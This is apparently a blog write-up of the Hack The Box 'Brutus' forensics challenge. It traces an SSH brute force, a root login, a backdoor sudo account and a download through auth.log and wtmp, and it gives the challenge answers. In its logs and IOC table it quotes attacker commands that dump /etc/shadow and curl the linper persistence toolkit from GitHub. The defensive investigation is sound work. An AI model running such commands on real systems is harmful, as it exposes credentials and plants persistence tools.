---
title: "HTB Sherlock: Brutus"
date: 2026-12-04
draft: false
description: "SSH brute force on a Confluence box. Tracing the whole thing through auth.log and wtmp: the brute force, the login, a backdoor account, and a sudo'd download."
categories: ["sherlocks"]
tags: ["htb", "sherlock", "easy", "linux", "auth.log", "wtmp", "ssh", "brute-force", "persistence"]
difficulty: "Easy"
---

```text
[sherlock]   Brutus
[difficulty] Easy
[artifacts]  auth.log, wtmp
[status]     pwned, 8/8
```

First Sherlock on the blog. This one's the intro to Linux log analysis and honestly it's pretty easy, but it's a good one to start with because `auth.log` and `wtmp` come up on basically every Linux IR case.

## Scenario

A Confluence server got brute forced over SSH. After the attacker got in they did some more stuff on the box, and we've got to track all of it using `auth.log` (plus `wtmp` for the actual login times). The point of the Sherlock is to show how much `auth.log` actually captures: the brute force, privilege escalation, persistence, and even some of the commands that got run.

## Artifacts

| File | What it is |
|------|------------|
| `auth.log` | Text log. SSH auth, PAM sessions, sudo, user/group changes. 385 lines here. |
| `wtmp` | Binary log of logins, logouts and reboots. Needs a parser to read it. |
| `utmp.py` | Parser script HTB gives you for `wtmp`. |

## Tools

- `grep` and your eyes for `auth.log`
- `utmpdump` / `last` / the provided `utmp.py` for `wtmp`

---

## Task 1: Attacker IP

> What is the IP address used by the attacker to carry out a brute force attack?

**Answer:** `65.2.161.68`

Pull every failed attempt and count by source IP. Only one IP shows up and it's hammering the box:

```bash
grep -E "Failed password|Invalid user" auth.log | grep -oE "from [0-9.]+" | sort | uniq -c
```

```text
     82 from 65.2.161.68
```

82 failed attempts all within a few seconds, cycling through usernames like `admin`, `backup`, `server_adm`, `svc_account`. Nobody types that fast, so this is an automated tool.

```text
Mar  6 06:31:31 ip-172-31-35-28 sshd[2325]: Invalid user admin from 65.2.161.68 port 46380
```

## Task 2: Compromised account

> The bruteforce attempts were successful and attacker gained access to an account on the server. What is the username of the account?

**Answer:** `root`

Grep for `Accepted password`:

```text
Mar  6 06:19:54 sshd[1465]: Accepted password for root from 203.101.190.9 port 42825 ssh2
Mar  6 06:31:40 sshd[2411]: Accepted password for root from 65.2.161.68 port 34782 ssh2
Mar  6 06:32:44 sshd[2491]: Accepted password for root from 65.2.161.68 port 53184 ssh2
Mar  6 06:37:34 sshd[2667]: Accepted password for cyberjunkie from 65.2.161.68 port 43260 ssh2
```

`203.101.190.9` is the legit admin. It shows up in `wtmp` logging in as `root` all the way back in January, before any of this. `65.2.161.68` gets root.

Look at the 06:31:40 login though. It opens and closes in the **same second**:

```text
Mar  6 06:31:40 sshd[2411]: Accepted password for root from 65.2.161.68 port 34782 ssh2
Mar  6 06:31:40 systemd-logind[411]: New session 34 of user root.
Mar  6 06:31:40 sshd[2411]: Disconnected from user root 65.2.161.68 port 34782
```

That's the brute force tool landing the right password and bailing. The attacker comes back a minute later at 06:32:44 to log in by hand, and that's the session that matters.

## Task 3: Manual login time (wtmp)

> Identify the UTC timestamp when the attacker logged in manually to the server and established a terminal session.

**Answer:** `2024-03-06 06:32:45`

`auth.log` gives you the *authentication* time (06:32:44), but the question wants the terminal session from `wtmp`, which is one second later:

```text
USER   2549   pts/1   root         65.2.161.68   2024-03-06 06:32:45
DEAD   2491   pts/1                              2024-03-06 06:37:24
USER   2667   pts/1   cyberjunkie  65.2.161.68   2024-03-06 06:37:35
```

**Gotcha:** `wtmp` stores epoch time and most parsers convert it to *your* local timezone. If your answer is off by a few hours, that's why. Set `TZ=UTC` (e.g. `TZ=UTC utmpdump wtmp`) or convert it yourself.

## Task 4: Session number

> What is the session number assigned to the attacker's session for the user account from Question 2?

**Answer:** `37`

`systemd-logind` logs a session number on every login:

```text
Mar  6 06:32:44 systemd-logind[411]: New session 37 of user root.
```

Watch out for session 34. That one is the 0-second brute force tool login from Task 2, so 37 is the attacker's interactive session.

## Task 5: Backdoor account

> The attacker added a new user as part of their persistence strategy and gave this new user account higher privileges. What is the name of this account?

**Answer:** `cyberjunkie`

All of this happens inside session 37. Group, user, password, then sudo:

```text
06:34:18 groupadd[2586]: new group: name=cyberjunkie, GID=1002
06:34:18 useradd[2592]: new user: name=cyberjunkie, UID=1002, GID=1002, home=/home/cyberjunkie, shell=/bin/bash, from=/dev/pts/1
06:34:26 passwd[2603]: pam_unix(passwd:chauthtok): password changed for cyberjunkie
06:35:15 usermod[2628]: add 'cyberjunkie' to group 'sudo'
06:35:15 usermod[2628]: add 'cyberjunkie' to shadow group 'sudo'
```

`from=/dev/pts/1` ties it straight back to the attacker's terminal from the wtmp output.

## Task 6: MITRE sub-technique

> What is the MITRE ATT&CK sub-technique ID used for persistence by creating a new account?

**Answer:** `T1136.001`

[Create Account: Local Account](https://attack.mitre.org/techniques/T1136/001/). `cyberjunkie` was created as a local user on the box, which is sub-technique `.001`.

## Task 7: End of first session

> What time did the attacker's first SSH session end according to auth.log?

**Answer:** `2024-03-06 06:37:24`

```text
Mar  6 06:37:24 sshd[2491]: Disconnected from user root 65.2.161.68 port 53184
Mar  6 06:37:24 sshd[2491]: pam_unix(sshd:session): session closed for user root
Mar  6 06:37:24 systemd-logind[411]: Removed session 37.
```

Matches the `DEAD` record in `wtmp`. Ten seconds later they're back in as `cyberjunkie`.

## Task 8: sudo download

> The attacker logged into their backdoor account and utilized their higher privileges to download a script. What is the full command executed using sudo?

**Answer:** `/usr/bin/curl https://raw.githubusercontent.com/montysecurity/linper/main/linper.sh`

sudo logs every command it runs, so this is right there:

```text
06:37:57 sudo: cyberjunkie : TTY=pts/1 ; PWD=/home/cyberjunkie ; USER=root ; COMMAND=/usr/bin/cat /etc/shadow
06:39:38 sudo: cyberjunkie : TTY=pts/1 ; PWD=/home/cyberjunkie ; USER=root ; COMMAND=/usr/bin/curl https://raw.githubusercontent.com/montysecurity/linper/main/linper.sh
```

Two things here. First they test their new sudo rights by dumping `/etc/shadow` (password hashes, so that's credential access). Then they pull down **linper**, which is a Linux persistence toolkit. So they're planning to dig in even deeper than one backdoor account.

---

## Timeline

All times UTC, 2024-03-06.

| Time | Event | Source |
|------|-------|--------|
| 06:19:54 | Legit admin logs in as root from `203.101.190.9` | auth.log |
| 06:31:31 | Brute force starts from `65.2.161.68` | auth.log |
| 06:31:40 | Tool cracks root, logs in and drops in the same second (session 34) | auth.log |
| 06:32:44 | Attacker authenticates as root manually (session 37) | auth.log |
| 06:32:45 | Terminal session on `pts/1` | wtmp |
| 06:34:18 | `cyberjunkie` user + group created | auth.log |
| 06:34:26 | Password set for `cyberjunkie` | auth.log |
| 06:35:15 | `cyberjunkie` added to `sudo` group | auth.log |
| 06:37:24 | Root session 37 ends | auth.log, wtmp |
| 06:37:34 | Attacker logs back in as `cyberjunkie` (session 49) | auth.log, wtmp |
| 06:37:57 | `sudo cat /etc/shadow` | auth.log |
| 06:39:38 | `sudo curl` downloads `linper.sh` | auth.log |

## MITRE ATT&CK

| Tactic | Technique | ID | Evidence |
|--------|-----------|----|----------|
| Credential Access | Brute Force: Password Guessing | T1110.001 | 82 failed SSH logins from one IP |
| Initial Access | Valid Accounts: Local Accounts | T1078.003 | Root login with the cracked password |
| Lateral Movement | Remote Services: SSH | T1021.004 | Interactive SSH sessions as root and cyberjunkie |
| Persistence | Create Account: Local Account | T1136.001 | `useradd cyberjunkie` |
| Persistence / Priv Esc | Account Manipulation | T1098 | `usermod` adds cyberjunkie to `sudo` |
| Credential Access | OS Credential Dumping: /etc/passwd and /etc/shadow | T1003.008 | `sudo cat /etc/shadow` |
| Command and Control | Ingress Tool Transfer | T1105 | `curl` pulls `linper.sh` |

## IOCs

| Type | Value |
|------|-------|
| IP | `65.2.161.68` |
| Account | `cyberjunkie` (UID/GID 1002, member of `sudo`) |
| URL | `https://raw.githubusercontent.com/montysecurity/linper/main/linper.sh` |

## Lessons learned

- **Session numbers matter.** The brute force tool and the attacker both log in as root from the same IP a minute apart. The session number is how you tell which one you actually care about.
- **auth.log vs wtmp times are different things.** auth.log is when the password checked out. wtmp is when the terminal session started. They're usually a second apart, and the question will want one specifically.
- **Watch the timezone on wtmp parsers.** Easy way to lose points for no reason.
- **auth.log catches a lot of attacker activity.** useradd, passwd, usermod and full sudo commands all land in there. On a real box this would be one of the first files I pull.
- **Fixes for the real world:** no password auth on SSH (keys only), no direct root login (`PermitRootLogin no`), fail2ban or similar to kill brute forcing, and alert on new users / sudo group changes.
